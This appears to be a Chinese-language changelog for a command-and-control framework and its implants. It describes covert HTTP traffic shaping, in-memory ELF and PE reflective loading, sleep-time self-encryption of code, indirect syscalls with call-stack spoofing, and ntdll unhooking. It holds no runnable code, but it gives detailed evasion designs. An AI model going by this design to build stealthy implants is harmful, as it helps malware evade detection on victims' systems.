    保留策略、取消关闭）、soak 连续模式与进度、`cmd/teamserver/unlock_test.go`
    与 `internal/server/inproc_restart_test.go`（死手锁后同进程口令重启）。
  - M11 后续仍待：SSO/外部身份、团队级数据库分区、72h 真实长稳运行与更大规模
    压测、FIDO2/WebAuthn 原生硬件密钥、边缘基础设施自动化、OOB 外部托管化。
- **P1/M13 传输隐蔽第一批（Malleable/Shaping DSL v2）：Header/Cookie/Query 载体、随机路由与响应头解析（2027-01-03）**：
  - **载波放置扩展**（`internal/shaping`）：新增 `placement` 值 `header`、`cookie`、`query`（上游三种均支持；下游支持 `header`/`cookie`，拒绝 `query`）；默认字段名分别区分：上游 header `X-CS-Data`/`X-CS-Pad`/`X-CS-Ts`、cookie `sid`/`pad`/`ts`、query `p`/`pad`/`ts`，下游 header `X-CS-Reply`/`X-CS-Pad`/`X-CS-Ts`、cookie `sid`/`pad`/`ts`。`payload_field`、`chaff_field`、`timestamp_field` 与 `extra_fields` 在非 body 放置下统一进入载体：header 放置规范化为 HTTP Header（Canonical 名称、值不得含 CR/LF/NUL），cookie 放置拼接 `Cookie`（值 `QueryEscape`/percent-encode），query 放置合并进 URL 查询串（可与 query gate token 并存，禁止重名）。下游 cookie 以单个 `Set-Cookie: <payload>=<encoded>; Path=/; HttpOnly` 返回（仅承载载荷，忽略额外字段/chaff/ts）。非 body 放置不再默认注入 `Content-Type`（显式配置时才携带），body 为空；原有 `json/form/template/raw` 行为与默认保持不变。
  - **严格校验**：新增 token 名称/Header 值校验；拒绝 header 放置与 `Content-Type`、gate token header 或下游静态 header 重名，拒绝 cookie 放置与下游静态 `Set-Cookie` 冲突，拒绝 query 放置与 query gate token 参数重名，拒绝重复静态 header，并保持 body 放置的 `validateFieldSet` 冲突检查；`LintProfile` 对 header/cookie/query 载体追加可见性/大小限制警告；`SummarizeProfile`/`DiffProfiles` 新增 `route_mode`。
  - **随机路由**：`Profile.RouteMode`（JSON `route_mode`，`""`/`first` 保持首项，`random` 每请求从 `hosts`/`methods`/`paths` 中独立随机选择）；Go/Rust 两端使用加密/系统随机源；网关与边缘仍按 profile 白名单逐项校验。
  - **响应头解析与收发**：Go 新增 `DecodeRequest(p, header, rawQuery, body)` 与 `DecodeResponse(p, header, body)`（保留 `DecodeRequestPayload`/`DecodeResponsePayload` 作为 body 专用包装并拒绝非 body 放置）；`EncodeRequest`/`EncodeResponse` 支持 header/cookie/query 载体及下游 `Set-Cookie`；`DryRunProfile` 改走新 API，覆盖所有放置。`internal/gateway/beacon.go` 与 `internal/edge/gateway.go` 的直接塑形 HTTP 解码改用完整请求上下文（Header + RawQuery + Body）；WebSocket 塑形帧仍仅 body 放置。Rust `src/shaping.rs` 实现完全对应的常量、校验、`route_mode`、`decode_request`/`decode_response` 与编码逻辑；`src/carrier.rs` 塑形 HTTP 捕获响应头（含 `Set-Cookie`/payload Header）后调用 `decode_response`，塑形 WS 模式显式拒绝非 body 放置。
  - **测试**：Go `internal/shaping/shaping_test.go` 新增 `TestHeaderCookieQueryPlacementsAndRandomRoutes`（header 上/下游、cookie 上/下游、query 上游 + query gate token、64 次随机路由覆盖 2 组 host/method/path、DryRun、校验冲突表）；Rust `tests.rs` 新增 `shaping_header_cookie_query_placements_and_random_routes`（同矩阵 + 校验）；新增 Linux e2e `tests/e2e/m9_beacon_shaping_header_test.go` `TestM9BeaconShapingHeaderAndCookie`（真实 Teamserver + `--beacon-shaping` Rust 载荷，Profile 为 header 上游 + cookie 下游 + `route_mode=random` 双路径/双方法，`linux.whoami` COMMITTED）。
  - **验证**：Rust Windows 95 正常/89 ghost、Linux（WSL2）85/80；Go `go test -short ./...`、`go vet ./...`、`go build ./...`、`go mod tidy -diff` 通过；WSL e2e `TestM9BeaconShapingHeaderAndCookie` **PASS 175.11s**、`TestM9BeaconShapingDirect` **PASS 263.95s**、`TestM9EdgeWebSocketCarrier` **PASS 97.94s**。
  - **边界**：header/cookie/query 载体值受 HTTP Header/Cookie/URL 大小限制，且可能被反向代理/访问日志记录（`LintProfile` 已提示）；下游 cookie 仅单 `Set-Cookie` 载荷（不支持多 Cookie/属性模板），丢弃 extra/chaff/ts；header/cookie/query 放置仅支持 HTTP 载体，塑形 WebSocket 帧要求上/下游均为 body 放置；`route_mode=random` 为无状态逐请求随机，不是按会话固定或加权路由；尚未实现按载荷/按会话 profile override、响应状态码/响应头模板解析、随机填充长度之外的流量速率/gate 抖动；不新增依赖、不修改 proto/数据库迁移。
- **P1/M13 隐蔽基线第二十二批：Linux Ghost 同进程 ELF 反射、核心 `.text` 深睡自加密与全局事件唤醒（2027-01-02）**：
  - **crate lib/bin + 同进程 ELF 加载**：`implant/workhorse-rs` 拆分为 `src/lib.rs`（全部模块 + `run_embedded` + 导出 `#[no_mangle] extern "C" fn ghost_entry`）与薄 `src/main.rs`，`Cargo.toml` 新增 `[lib] crate-type=["cdylib","rlib"]`；`rustbuild.Options.Library` 支持 `cargo build --lib` 并定位 cdylib；`c2ctl build --ghost-native --goos linux` 构建 `ghost-core.so`（Linux Ghost 核心）。`ghostbuild.BuildLinux` 改用 XChaCha20-Poly1305 密封 Linux 核心（`nonce||ciphertext||tag`），包 header 的 `reserved0` 记录 loader 配置长度、`core_off=56+config_len`，配置 `[mode][payload]` 为模式 0 内嵌 32 字节 lab 主密钥或模式 1 仅环境变量名；Go loader 改为 `CGO_ENABLED=1` + `-linkmode=external -extldflags=-Wl,--export-dynamic`，解密后写入 sealed memfd（`F_SEAL_SEAL|SHRINK|GROW|WRITE`），对 ET_DYN 共享核心 `/proc/self/fd/N` `dlopen(RTLD_NOW|RTLD_LOCAL)` + `dlsym("ghost_entry")` 在同进程调用（ET_EXEC 核心保留 `/proc/self/fd/N` exec 回退），不再使用 memfd exec 作为主路径；`BuildLinux` 要求 linux/amd64 主机与 cgo/gcc/Go 工具链。
  - **深睡核心可执行段自加密**：新增配置 `provision.ImplantConfig.TextSelfEncrypt`（JSON `text_self_encrypt,omitempty`，默认 false）、BuildFactory `Spec.TextSelfEncrypt`、`c2ctl build`/`implant enroll --text-self-encrypt` 与 build spec 记录；Rust `src/textprotect.rs` 在 `ghost_entry` 标记的 library mode 下把 Tokio 运行时切为 `current_thread`（避免工作线程在自加密期间执行该 DSO），L3 深睡（≥5s、无活动任务/工作器）且回调存在时通过 `dl_iterate_phdr` 收集本 DSO 的全部可执行 PT_LOAD 页对齐范围并转交 Go loader 导出回调 `csGhostLoaderTextSleep(ranges,count,sleep_ms)`；Go 侧每范围随机 XChaCha20-Poly1305 nonce、同一随机 key，原地加密后 `mprotect(PROT_READ)` 并 `time.Sleep`（上限 24h），唤醒时 `mprotect(RW)` 解密验证后恢复 `PROT_READ|PROT_EXEC`；加密失败路径回滚已加密范围，唤醒认证失败直接 `_exit` 不执行损坏代码；打印 `text self-encrypt sleep_ms=... ranges=... bytes=...` 供验证；默认关闭，普通二进制/Windows/无加载器回调时为 no-op。
  - **全局事件唤醒**：新增 `src/wake.rs`（进程级 `Notify` hub，`set_notify`/`notify_one` 保存 permit 避免睡眠边界丢唤醒）；`bof_job` 终态唤醒委托该 hub；`pivot::enqueue`、`relay::round_trip` 与 `relay` P2P TCP accept 均调用 `wake::notify()`；主循环空闲 `select!` 与 `sleep_with_guard` 可被任务/异步 BOF/出站队列事件提前唤醒；新增单测 `notify_wakes_parked_waiter_and_stores_permit`。
  - **Stage-1 运行时卸载**：`implant/ghost/stage1/stage1.c` 在核心入口正常返回时调用 `cs_cleanup_image`（RW→清零→`VirtualFree`）并清除 `g_image_base`/`g_image_size`，补齐核心映像的卸载清理路径（正常植入体仍运行至进程退出）。
  - **验证**：Rust Windows 94 正常/88 ghost、Linux（WSL2）84/79；Go `go test -short ./...`、`go vet ./...`、`go build ./...`、`go mod tidy -diff`、`./scripts/supply-chain-check.sh` 通过；Windows `internal/ghostbuild` 全量 PASS 18.37s（原生链/延迟导入/CFG/旧 Stage-0）；WSL `internal/ghostbuild` PASS 6.38s、`implant/ghost/loader-linux` 单测 PASS（加密期间密文不可读/恢复后 RX）；WSL `CYBERSTRIKE_RUST_E2E=1 TestRustWorkhorseDefaultBuildSmoke` PASS 219.33s（真实 Rust `--ghost-native --text-self-encrypt --sleep 6` 核心经同进程 dlopen 上线、日志确认深睡自加密并恢复后 `linux.whoami` COMMITTED）；Windows 同 smoke PASS 354.01s；WSL `TestM10BofAsyncJobLifecycle` PASS 106.46s。
  - **边界**：Linux 同进程反射依赖 Go cgo/`dlopen` 动态链接器（不是手写 ELF 装载器），`BuildLinux` 仅支持 linux/amd64 主机；Go loader 与 Rust Rust 核心共存同一进程（Go 运行时线程不执行核心 `.text`，但 Go signal/线程占位仍存在）；深睡 `.text` 自加密仅在 Linux Ghost 共享核心 library mode 生效，普通独立二进制与 Windows Ghost 主 `.text` 仍未加密；自加密期间无事件唤醒（定时唤醒后恢复），需要深睡（≥5s）且无活动任务；核心 `.text` 页为只读密文（非 `PROT_NONE`），同进程内存读取仍可看到密文与 Go heap 中的临时 key/tag；`current_thread` 运行时使 Ghost 共享核心任务调度单线程（阻塞任务仍走 blocking pool）；Stage-1 运行时卸载仅覆盖核心入口正常返回，核心 `ExitProcess` 仍按进程退出；非经 CreateThread hook 的系统线程无扩展 TEB TLS、EXE 核心无 DllMain/loader 通知（核心自建线程均经 IAT hook）；全局事件唤醒不改变协议轮询/心跳长尾策略。
- **P1/M13 隐蔽基线第二十一批：Ghost 反射加载器 CFG 注册（2027-01-02）**：
  - `implant/ghost/stage1/stage1.c` 新增 `cs_va_to_rva` 与 `cs_register_cfg`，在导入/延迟导入解析、TLS 初始化、`RtlAddFunctionTable` 之后、节 W^X 保护之前调用：解析 `IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG`（目录 10，要求 size ≥148 且在 image 内），读取 `GuardCFFunctionTable`（偏移 128，VA）、`GuardCFFunctionCount`（偏移 136）与 `GuardFlags`（偏移 144）；要求 `GuardFlags` 同时含 `0x100`（CF_INSTRUMENTED）与 `0x400`（CF_FUNCTION_TABLE_PRESENT）；把表 VA 转换为 RVA（依次接受加载基址、preferred base、裸 RVA），步长 `4 + ((GuardFlags >> 28) & 0xF)` 并做边界/65536 上限校验；通过 `LoadLibraryA("kernel32.dll")`/`GetProcAddress` 解析 `SetProcessValidCallTargets`，分配 `CFG_CALL_TARGET_INFO` 数组（offset=函数 RVA、flags=1 `CFG_CALL_TARGET_VALID`），跳过 0/越界条目后调用 `SetProcessValidCallTargets(GetCurrentProcess(), base, size_of_image, n, targets)`，最后释放数组；API 缺失/调用失败为 best-effort 忽略，不阻断加载。
  - CET：继续依赖既有 `RtlAddFunctionTable` 注册 `.pdata` 异常/展开表、W^X 节保护与编译器插入的 ENDBR；核心映射映像按既有设计常驻至进程退出（不做 unload）。
  - 测试：`internal/ghostbuild/build_test.go` 新增 `injectSyntheticLoadConfig`（向测试核心 PE 注入 `.lcfg` 节、Load Config 数据目录 10、GuardFlags 0x500 与指向入口 RVA 的 GuardCF 表项）与 `TestGhostNativeLoadConfigCFGRegistration`（经 `ghostbuild.Build` 包装后运行，断言核心仍写出 `hello-from-staged-core` marker）；`TestGhostNativeChainBuildAndRun` 回归通过。验证：Windows 完整 `go test ./internal/ghostbuild -count=1` PASS 13.63s、WSL Linux 2.71s；Rust 未改（93/87、83/78 保持）。
  - 边界：CFG 为 best-effort 注册，仅处理 `GuardCFFunctionTable`（未处理 address-taken IAT/长跳转/导出抑制表）；合成测试核心未启用 CFG 插桩，测试验证 Load Config 解析与 API 调用路径不破坏正常执行，不验证 CFG 强制拦截；CET 无额外内核/影子栈注册调用（依赖编译器 ENDBR 与既有异常表注册）；非经 CreateThread hook 创建的线程仍无扩展 TEB TLS 数组（non-hook thread TLS 未覆盖）；未实现 DllMain/loader 通知或运行时卸载映像。
- **P1/M13 隐蔽基线第二十批：异步 BOF 轮询输出流式转发 `job.output`（2027-01-02）**：
  - `internal/server/jobs.go`：`jobRecord` 新增 `outputCursor`（已转发字节游标，随 Job 生命周期内存态）。
  - `internal/server/jobs_bof.go`：`observeTaskResult` 在 `poll` 成功结果上调用 `emitBofAsyncOutput`（在 bytes_out/终态更新前）：解析 Struct 的 `output`/`offset`/`next_offset`/`truncated`，按 `outputCursor` 去重（`start=max(offset,cursor)`，只转发未发送后缀；同一区间重复 poll 不重复发），单事件上限 4 KiB、单次观察上限 64 KiB，按 `UTF-8` 字节切片并 base64 编码，写入 outbox `topic=job.output`、`aggregate_type=job`、`aggregate_id=job_id`、`trace_id=rec.traceID`，payload JSON 为 `{job_id, session_id, offset, next_offset, output_base64, remaining_bytes, truncated}`；`truncated` 在剩余未发字节>0 或 Workhorse 报告 truncated 时为 true；游标仅按已发出字节推进，未发完部分由下一次 poll 继续；不逐块写审计日志。
  - 测试：`internal/server/jobs_bof_test.go` 新增 `TestBofAsyncPollOutputStreamsOutboxEvents`（首次 poll `hello ` 发出 offset 0→6；重复 poll 不再发；累计快照 `hello world` 只发后缀 `world` offset 6→11；9000 字节大输出按 4 KiB 拆成 3 条事件、offset 连续且内容完整；验证 base64 解码、job/session 字段）；`internal/server` 全量、`go test -short ./...`、`go vet ./...`、`go build ./...` 通过；Linux e2e `TestM10BofAsyncJobLifecycle` 回归 PASS 89.14s。Rust 未改（93/87、83/78 保持）。
  - 边界：仅在操作员执行 `poll` 任务产生成功结果时转发（工作马遥测不携带输出内容、无服务端主动拉取/推送，因此不是实时订阅）；输出内容仅写入 outbox 事件（base64），不写入 `async_bof_jobs` 表；单事件 4 KiB、单次观察 64 KiB 上限，超出部分留在 Workhorse 缓冲中等待后续 poll；不提供 Web UI 输出查看器（事件可经 SSE/WatchEvents 消费）；Job 重启/重连后 `outputCursor` 归零（恢复后的 Job 首次 poll 会转发其返回区间内的内容）；`job.output` 事件沿用 `job` 聚合类型的项目过滤行为；无审计事件（仅 outbox），outbox 保留策略沿用现有 outbox 语义。
- **P1/M13 隐蔽基线第十九批：间接系统调用返回地址链混淆 `call_stack_spoof`（2027-01-02）**：
  - 新增可选配置 `call_stack_spoof`（默认 `false`；仅 Windows/amd64 且 `indirect_syscall=true` 时生效）：`provision.ImplantConfig.CallStackSpoof`（JSON `call_stack_spoof,omitempty`）、BuildFactory `Spec.CallStackSpoof`、`c2ctl build`/`c2ctl implant enroll --call-stack-spoof`、Web `/api/web/build`、`/api/web/preflight` 接收并回显、`PayloadsView` 新增「调用栈混淆（间接系统调用返回地址链）」复选框（仅 Windows 且已勾选间接系统调用时可用，取消间接系统调用会同步取消，重建 `web/dist`）；payload build spec 记录 `call_stack_spoof`。
  - Rust `implant/workhorse-rs/src/syscalls.rs`：`configure(indirect, stack_spoof)` 维护 `ENABLED`/`STACK_SPOOF`；`indirect::Table` 同时生成普通存根与带栈帧伪装的存根（每个存根 64 字节槽位）。`find_gadgets` 在 ntdll 可执行节收集最多两个 `0F 05 C3`（`syscall; ret`）leaf 存根，取 `ret` 字节地址（gadget+2）作为伪返回站点。伪装存根布局：`mov r10, rcx` → 按栈参数个数复制第 5 个参数（`[rsp+0x28]`→`[rsp+0x18]`）与第 6 个参数（`[rsp+0x30]`→`[rsp+0x20]`）（`NtAllocateVirtualMemory`=2、`NtProtectVirtualMemory`=1、`NtFreeVirtualMemory`=0）→ `mov rax, fake2; push rax; mov rax, fake1; push rax`（两次 push 保持 16 字节栈对齐）→ `mov eax, ssn` → `jmp qword ptr [rip+0]` 到 ntdll syscall gadget。系统调用期间栈顶返回地址链呈现两个 ntdll `ret` 帧，返回时依次 `ret` 弹出伪帧并回到真实调用者；`alloc_rw`/`protect_mem`/`free_mem` 按开关选择普通或伪装存根；`indirect_self_test` 同时验证普通与伪装存根的 Nt 分配/保护/释放往返。
  - 测试：Rust `config_call_stack_spoof_default_and_parse`；扩展 `windows_indirect_syscall_memory_and_loader` 在 `spoof=false/true` 两种配置下断言 `enabled`/`stack_spoof_enabled`、封装分配/保护 RW→RO→RW/释放，并对 `bof_demo.o` 进程内运行返回 15（覆盖 5/6 参数栈复制正确性）；Go `internal/provision` `TestCallStackSpoofConfigRoundTrip`、`internal/buildfactory` `ParseSpec` 断言；Windows e2e `TestWindowsBofAsyncStreamingAndInProcessCrashGuard` enroll 同时加 `--indirect-syscall --telemetry-evasion --api-unhook --call-stack-spoof` 并断言配置四字段为 true，真实 release Workhorse 在伪装存根下完成 in-process BOF 崩溃隔离与正常 BOF。验证：Windows Rust 93 正常/87 ghost、Linux（WSL2）83/78、Go provision/buildfactory/server/c2ctl 测试、Web `npm run typecheck`/`npm run build` 通过；Windows e2e PASS 102.05s。
  - 边界：有限调用栈欺骗——仅对三个 Nt 加载器内存系统调用的间接存根压入两个 ntdll leaf `ret` 返回地址帧，不合成包含 kernel32/完整 unwind 信息的调用链，不覆盖其他 API 或 BOF 内部调用；依赖 `indirect_syscall=true`，否则忽略；仅支持最多 6 个参数的系统调用（本批 3 个函数）；不改变 syscall 指令仍位于 ntdll gadget 的事实；该栈帧操作可能被 EDR/AV 行为检测；默认关闭，无日志/审计，启用状态记录在构建 spec/血缘。
- **P1/M13 隐蔽基线第十八批：异步 BOF 作业历史持久化（SQLite）（2027-01-02）**：
  - 新增迁移 `internal/store/migrations/0028_async_bof_jobs.sql`：`async_bof_jobs` 表（`job_id` 主键、`session_id`/`vrf_id`/`entry`/`state`/`operator`/`trace_id`/`output_bytes`/`error`/`started_at`/`updated_at`/`finished_at`/`deadline_at`/`params_json`）及 `(session_id,state)`、`(finished_at)` 索引。
  - `internal/server/jobs.go`：`registerJob` 在同一事务内为 `bof_async` 作业写 `job.opened` outbox/审计并 `INSERT ... ON CONFLICT(job_id) DO UPDATE` 持久化（恢复时重置状态/输出字节/终态时间）；`finishJob` 在同一事务写 `job.closed`/审计并更新持久化行 `state/error/output_bytes/updated_at/finished_at`；新增 `jobManager.removeFinished(jobID)` 清除历史占位。
  - `internal/server/jobs_bof.go`/`app.go`：`setBofAsyncBytes` 在更新内存 `bytes_out` 的同时以累计最大值更新 SQLite；`loadPersistedBofAsyncJobs(ctx)` 在 `App.Start` 服务启动前调用——先把上个服务进程遗留的非终态（RUNNING/CANCELLING）行标记为 FAILED（error `server restarted before terminal update` 与时间戳），再加载最近 128 条终态历史到 `jobManager.finished`（保留 summary/deadline/bytes/error/timestamps）；`observeBofAsyncTelemetry` 对已存在但非活动的历史占位且遥测为非终态（例如 Workhorse 仍在运行的同 ID 作业）先 `removeFinished` 再恢复注册，SQLite 行由 upsert 重置为 RUNNING，后续终态继续落库。
  - 测试：`internal/server/jobs_bof_test.go` 新增 `TestBofAsyncJobsPersistedAcrossRestart`（完成作业落库字段/bytes=25/finished_at；新 `App` 加载后状态 COMPLETED/bytes=25/summary/VRF/finishedAt；重启时仍 RUNNING 的作业加载为 FAILED 且 error 含 `server restarted`；相同 job_id 遥测以 RUNNING/bytes=7 覆盖恢复为活动可取消作业，再以 COMPLETED/bytes=19 终态写回 SQLite）；`internal/store` 迁移幂等测试通过；Linux e2e `TestM10BofAsyncJobLifecycle` 回归 PASS 85.93s。验证：Go `go test -short ./...`、`go vet ./...`、`go build ./...`、`go test ./internal/store ./internal/server -count=1` 通过；Rust 未改（92/86、82/77 保持）。
  - 边界：仅持久化 `bof_async` 作业（PTY/Tunnel Job 仍为内存态）；不持久化输出内容（只存 `output_bytes`/error/状态）；SQLite 表不自动裁剪，启动最多加载最近 128 条历史；重启前仍 RUNNING 的行先被标为 FAILED，仅当 Workhorse 存活并通过遥测恢复时才会被同 ID 覆盖回 RUNNING；恢复后的历史/恢复 Job 无原始 Cancel 回调（恢复的活跃 Job 重新建立 Cancel）；历史加载依赖 `App.Start`（直接构造 App 的测试需显式调用加载函数）；不增加输出内容加密/转发或跨 Workhorse 重启恢复。
- **P1/M13 隐蔽基线第十七批：异步 BOF 作业遥测恢复与重连快照补发（2027-01-02）**：
  - `internal/server/jobs_bof.go`：telemetry 条目新增 `entry` 字段解析；`observeBofAsyncTelemetry` 遇到未知 `bofjob-*` 条目时：终态忽略，非终态调用 `registerRecoveredBofAsyncJob(sessionID, job)`——按遥测 `sessionID` 查询会话 `vrf_id`（会话不存在则忽略），以 `entry`/`deadline_at_ms` 重建服务端 Job（kind `bof_async`、summary `async BOF <entry>`、operator `operator`、新 trace id、`params_json` 含 `recovered:true`、Cancel 回调复用 `stopBofAsyncJob`），随后同帧继续应用 `output_bytes` 与终态映射；并发重复注册失败时回读已存在记录；非法 id/未知 session 仍忽略。
  - `implant/workhorse-rs/src/main.rs`：初始握手成功与 rekey 握手成功分支重置 `bof_jobs_sent = None`，使传输重连/TLS 重密钥后（包括 Teamserver 重启重连）下一轮 poll 即使作业摘要签名未变也会重新携带 `bof_jobs` telemetry，配合服务端遥测恢复逻辑还原仍存活的异步 BOF 作业。
  - 测试：`internal/server/jobs_bof_test.go` 新增 `TestBofAsyncTelemetryRecoversUnknownRunningJob`（未知 session 忽略、未知 RUNNING Job 经遥测恢复为可取消的 `bof_async` Job 且 `bytes_out=5`、params 含 recovered、随后 COMPLETED 终态关闭且 `bytes_out=9`、未知终态条目不被注册）；回归 `TestBofAsyncDeadlineReaper`/`TestBofAsyncTelemetryReconcilesServerJob`；Linux e2e `TestM10BofAsyncJobLifecycle` 回归 PASS 89.59s。验证：Windows Rust 92 正常/86 ghost、Linux（WSL2）82/77、`go test ./internal/server -count=1` 通过；Go `go test -short ./...`、`go vet ./...`、`go build ./...` 通过。
  - 边界：服务端 Job 注册表仍不落盘，恢复依赖 Workhorse 进程存活且保留作业内存态；仅恢复非终态（RUNNING）作业，Teamserver 重启期间已结束的作业历史不恢复；恢复后的 operator 为通用 `operator`、trace id 为新生成（无法还原原 start 任务 actor/trace）；恢复发生在重连握手成功后第一次携带 telemetry 的 poll；Workhorse 重启仍丢失全部作业；不恢复/不转发输出内容。
- **P1/M13 隐蔽基线第十六批：异步 BOF 终态事件驱动唤醒（2027-01-02）**：
  - `implant/workhorse-rs/src/bof_job.rs`：新增全局唤醒回调 `WAKE`（`OnceLock<Mutex<Option<Arc<Notify>>>>`）与 `set_wake_notify(Arc<Notify>)`/`wake_main()`（`notify_waiters()`）；仅在异步 BOF 状态从 `RUNNING` 转入终态（`COMPLETED`/`FAILED`/`STOPPED`）时唤醒主循环——`read_output_lines` 处理 helper `done` JSONL 行（`COMPLETED` 或带 error 的 `FAILED`）后触发；monitor 任务在 `stop_rx`/deadline/进程退出/异常路径把 `RUNNING` 置为 `STOPPED`/`FAILED` 后触发；中间输出片段不唤醒，避免无谓轮询。
  - `main.rs`：`TaskRuntime::new` 后注册 `bof_job::set_wake_notify(notify.clone())`；主循环 idle sleep 的 `notify` 监听因此会在异步 BOF 结束时立即返回，下一轮循环检测到 `bof_jobs` 摘要签名变化并把 telemetry 帧随 poll 发出（无额外轮询线程/定时器，不改变作业运行期间的 poll 节奏）。
  - 测试：Rust 新增 `bof_job::wake_tests::done_output_wakes_registered_notify`（`tokio::test`：注册 `Notify` 后向 `read_output_lines` 喂入 `done` JSONL，断言 waiter 在 500ms 内被唤醒且状态为 `COMPLETED`/`return_value=9`/输出 `hi`）；Linux e2e `TestM10BofAsyncJobLifecycle`（含遥测自动对账与 reaper 兜底）回归通过。验证：Windows Rust 92 正常/86 ghost、Linux（WSL2）82/77；Linux e2e PASS 106.59s（含 release 重编译）；Go 本批未改（上一批全量短测/vet/build 保持通过）。
  - 边界：仅在异步 BOF 终态转换时唤醒 Workhorse 主循环（不因输出增量/中间状态唤醒，不构成通用事件驱动调度器或长周期定时器）；仍依赖主循环下一次 poll 将遥测送达服务端（无服务端推送）；若终态发生时主循环正忙于 poll/处理帧，通知可能无等待者，但下一轮循环会因 `bof_jobs_sent` 签名比较自动补发 telemetry；不改变重连退避、心跳/睡眠/抖动/长尾策略。
- **P1/M13 隐蔽基线第十五批：异步 BOF 作业遥测自动对账（2027-01-02）**：
  - Rust `telemetry.rs`：`TelemetrySnapshot` 新增可选 `bof_jobs`（`skip_serializing_if = "Vec::is_empty"`）；`bof_job.rs` 新增 `telemetry_snapshot()`（`prune_finished` 后返回所有保留作业的 `summary_value` 列表：`job_id`/`entry`/`state`/时间戳/`output_bytes`/`truncated`/`return_value`/`exit_code`/`error`，不含输出内容）。
  - `main.rs` 跟踪上次成功发送的作业摘要签名 `bof_jobs_sent` 与待确认签名 `pending_bof_jobs_sig`：每次组装轮询包时计算 `bof_jobs` 快照，若非空且签名变化则在该次 poll 请求中携带 telemetry 帧（与周期性 15 分钟 telemetry 合并发送，`bof_jobs` 仅在需要时附加）；仅 poll 成功后在 `Ok(resp)` 更新 `bof_jobs_sent`，传输失败不会丢失下一次重发。
  - Gateway（`internal/gateway/gateway.go`）：新增 `telemetryHandler`/`SetTelemetryHandler`；poll 帧循环中收集经 16 KiB 截断的 telemetry payload，待同一请求内的 `tasks.HandleResults` 提交后同步调用 handler（确保 start 结果先注册服务端 Job，再由同批 telemetry 对账），并继续异步持久化 telemetry observation。
  - 服务端（`internal/server/app.go`、`jobs_bof.go`）：`App.Start` 注册 `gw.SetTelemetryHandler(app.observeBofAsyncTelemetry)`；handler 解析 `bof_jobs` 数组，忽略非法 `job_id`、未知/非活动 Job 及 session 不匹配条目，更新 `bytes_out`（`setBytesOut`），遇到终态 `COMPLETED`/`STOPPED→CANCELLED`/`FAILED` 调用幂等 `finishJob` 写入 `job.closed`/审计。操作员无需 poll 任务即可获知作业完成/失败。
  - 测试：Rust `task_start_limiter_and_telemetry_frame` 增补 `bof_jobs` 序列化断言；Go 新增 `TestBofAsyncTelemetryReconcilesServerJob`（错误 session/非法 id 忽略、RUNNING 更新 `bytes_out=7`、COMPLETED 关闭 `bytes_out=20`、重复 telemetry 不重复写 `job.closed`）；Linux e2e `TestM10BofAsyncJobLifecycle` 增补第二个 `bof_demo.o` 作业从不被操作员 poll 却由遥测自动转为 `COMPLETED`，以及未 poll 超时 spin 作业在不等待 reaper 的情况下由遥测转为 `FAILED`（error `timed out`，reaper 仍作为离线兜底）。验证：Windows Rust 91 正常/85 ghost、Linux（WSL2）81/76、`go test ./internal/gateway ./internal/server -count=1` 通过；Linux e2e `TestM10BofAsyncJobLifecycle` PASS 41.23s（复用 release Workhorse）；Go `go test -short ./...`、`go vet ./...`、`go build ./...` 通过。
  - 边界：遥测仅在 Workhorse 下一次 poll 时携带状态变化（非实时推送，受 poll/睡眠/退避节奏影响）；仅包含保留的最近作业摘要（结束作业最多保留 32 条，不含输出内容）；服务端忽略未注册 Job（Teamserver 重启后旧遥测无法重建注册表，仍由截止时间 reaper 兜底）；Workhorse 重启后作业失联，服务端最终由 reaper 清理；telemetry 负载经 gateway 16 KiB 截断，超限时 JSON 解析失败并忽略；不改变 poll 周期、不主动唤醒植入体、不转发流式输出内容。
- **P1/M13 隐蔽基线第十四批：异步 BOF 服务端截止时间对账与输出字节统计（2027-01-02）**：
  - `internal/server/jobs.go`：`jobSpec`/`jobRecord` 新增 `DeadlineAt`；新增 `jobManager.setBytesOut(jobID,total)`（按累计值取最大并刷新 updatedAt）与 `jobManager.expiredBofAsync(now, grace)`（返回 `bof_async` 且 `deadlineAt+grace` 已过的活动 Job）；`finishJob` 返回本次是否首次完成（`job.closed`/审计不重复）。
  - `internal/server/jobs_bof.go`：`observeTaskResult` 在 start 结果中读取 `deadline_at_ms` 写入 Job 截止时间；poll/stop 结果读取 `output_bytes` 调用 `setBytesOut` 更新 Job `bytes_out`（不保存输出内容）。新增 `reapExpiredBofAsyncJobs(now)`：对超过 Workhorse deadline + 5s 宽限仍无终态结果的活动 `bof_async` Job 调用 `finishJob(FAILED, "async BOF deadline exceeded (no terminal poll observed)")`；`runBofAsyncReaper` 在 `App.Start` 以 1s ticker 启动并纳入 Close 等待（`bofReaperDone`）。
  - 测试：`internal/server/jobs_bof_test.go` 现有 poll 用例断言 RUNNING→`bytes_out=12`、COMPLETED→`bytes_out=25`；新增 `TestBofAsyncDeadlineReaper`（过期 Job 被清理为 FAILED 且 error 含 `deadline exceeded`、仅写一次 `job.closed`、未来截止时间 Job 保持 RUNNING、重复清理返回 0）；Linux e2e `TestM10BofAsyncJobLifecycle` 增补 `timeout_ms=1000` 的 spin 作业在从未 poll 的情况下由服务端 reaper 转为 `FAILED`（error 含 `deadline exceeded`）。验证：`go test ./internal/server -run TestBofAsync -count=1` 通过；Linux e2e `TestM10BofAsyncJobLifecycle` PASS 108.75s（含重编译）；Go `go test -short ./...`、`go vet ./...`、`go build ./...` 通过；Rust 未改（91/85、81/76）。
  - 边界：服务端仅记录 `output_bytes` 数值，不保存/转发输出内容（内容仍在 poll 任务结果）；对账仅依据 start 结果给出的 `deadline_at_ms`，Job 在 Workhorse 侧提前完成但从未再 poll 时服务端仍会显示 RUNNING 直至 deadline+5s 被清理或发生 poll/stop；不主动向植入体轮询、不跨重启恢复、不改变 Workhorse 侧作业内存态；`bytes_in` 仍为 0；宽限固定 5s。
- **P1/M13 隐蔽基线第十三批：Windows ntdll 导出入口去钩子 `api_unhook`（2027-01-02）**：
  - 新增可选配置 `api_unhook`（默认 `false`，不改变旧行为；仅 Windows/amd64 生效）：`provision.ImplantConfig.ApiUnhook`（JSON `api_unhook,omitempty`）、BuildFactory `Spec.ApiUnhook`（YAML/JSON `api_unhook`，写入嵌入配置与构建/血缘 spec）、`c2ctl build`/`c2ctl implant enroll --api-unhook`、Web `/api/web/build`、`/api/web/preflight` 接收并回显、`PayloadsView` 新增「API 去钩子（ntdll unhook）」复选框（非 Windows 目标自动禁用/复位，重建 `web/dist`）；payload build spec 记录 `api_unhook`。
